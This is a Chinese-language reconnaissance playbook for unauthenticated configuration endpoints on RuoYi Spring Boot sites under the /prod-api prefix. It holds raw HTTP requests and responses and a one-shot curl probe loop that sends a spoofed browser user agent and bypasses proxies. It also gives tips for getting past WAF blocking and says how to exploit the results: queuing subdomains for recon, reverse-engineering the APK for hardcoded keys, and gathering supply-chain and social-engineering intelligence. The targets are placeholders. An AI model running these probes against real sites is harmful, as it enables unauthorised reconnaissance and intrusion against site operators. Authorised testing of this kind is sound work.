# RuoYi / 若依 · /prod-api 配置类接口漏鉴权（零凭据）

## 0. 前置
- 目标为 RuoYi 前后端分离站（Vue SPA + Spring Boot，所有后端调用走 `/prod-api` 前缀）
- 公网可达即可，**无需任何账号 / Cookie / Token**
- `/djson.json` 不在 `/prod-api` 前缀下，位于站点根。前端 bundle 里可见硬编码：
  `u().baseUrl.replace("/prod-api", "/djson.json")`

## 1. 原始请求（四正两负，逐发复现）

### 1.1 GET /djson.json —— 业务跳转配置
```
GET /djson.json HTTP/1.1
Host: <target>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
```
```
HTTP/1.1 200 OK
{"Url":"https://www3.<主域>/"}
```
→ 泄露业务跳转子域 `www3.<主域>`（新的资产扩线种子）

### 1.2 GET /prod-api/common/csUrl —— 第三方客服系统外链
```
GET /prod-api/common/csUrl HTTP/1.1
Host: <target>
```
```
HTTP/1.1 200 OK
{"code":200,"msg":"操作成功","data":"https://<第三方客服域>/chat/index?channelId=<REDACTED>"}
```
→ 泄露境外第三方客服系统域名与渠道 ID（供应链 / 社工面；channelId 属半凭据，落库已脱敏）

### 1.3 GET /prod-api/apk/downUrl —— APK 分发直链
```
GET /prod-api/apk/downUrl HTTP/1.1
Host: <target>
```
```
HTTP/1.1 200 OK
{"code":200,"msg":"操作成功","data":"https://apk4.<主域>/<name>.apk"}
```
→ 泄露 APK 分发子域 + 客户端直链，可直接下载做前端逆向 / 协议还原取真实接口

### 1.4 GET /prod-api/notice/list/1 —— 公告列表
```
GET /prod-api/notice/list/1 HTTP/1.1
Host: <target>
```
```
HTTP/1.1 200 OK
{"code":200,"msg":"操作成功","data":[]}
```
→ 本次为空数组（无内容泄露），但接口本身零鉴权，换 `list/2` 等可继续探；重点是把「前缀可匿名访问」这件事坐实

### 1.5 阴性对照（必做）—— GET /prod-api/getInfo
```
GET /prod-api/getInfo HTTP/1.1
Host: <target>
```
```
HTTP/1.1 200 OK
{"msg":"登录过期，请重新登陆","code":401}
```
→ **关键判据**：同一后端其它接口确实要求鉴权，因此上面几条是「单点漏挂鉴权」，
   而不是「整站鉴权失效」。报告口径必须带这个对照，否则会被复核推翻。

## 2. 一键探针
```bash
H='https://<host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
for p in /djson.json /prod-api/common/csUrl /prod-api/apk/downUrl /prod-api/notice/list/1 /prod-api/getInfo ; do
  printf '%-30s ' "$p"
  curl -sk --noproxy '*' -A "$UA" -H 'Accept: application/json' \
       -w '%{http_code} %{size_download}B ct=%{content_type}\n' "$H$p"
  sleep 2
done
```

## 3. 判据
| 观测 | 结论 |
|---|---|
| 前 4 条 200 + `application/json` + 有 `Url`/`data` 字段 | 命中 |
| `/prod-api/getInfo` → `code:401 登录过期` | 单点漏挂，成立 |
| `/prod-api/getInfo` 也 200 且回业务数据 | 全站鉴权失效，归因不同，另行定性 |
| `/djson.json` 404 | 该站前端无此端点；去 bundle 里 grep `djson` 找实际路径 |
| 全部 403 / 503 | 前置 WAF/CDN 拦 curl 默认 UA，换桌面 UA |
| 000 / TLS EOF / 502 | 走了代理，必须 `--noproxy '*'` |

## 4. 常见失败原因（按出现频率）
1. **走了本地/平台 mitm 代理** —— 响应被改写或直接 502/000，这是本类目标第一大假阴性来源
2. **curl 默认 UA 被 WAF 拦** —— 一定要带桌面 Chrome UA
3. **尾斜杠差异** —— `/prod-api/common/csUrl/` 与不带斜杠在部分版本表现不同，两种都试
4. **前端版本差异** —— 部分 RuoYi 定制版把 `/djson.json` 改名成 `/json.json`、`/config.json`，或直接内联进 index html
5. **接口存在但被网关改写为 404** —— 用 `/prod-api/captchaImage` 先确认 `/prod-api` 前缀本身可达

## 5. 产出怎么用
- `www3.<主域>` → 新子域，进 recon 队列
- `apk4.<主域>/xxx.apk` → 下载客户端，静态提取真实接口前缀 / 签名算法 / 硬编码密钥（走 frontend-reverse）
- 第三方客服域 + channelId → 供应链与社工面情报
- `/prod-api/notice/list/{n}` → 运营节奏与公告时间线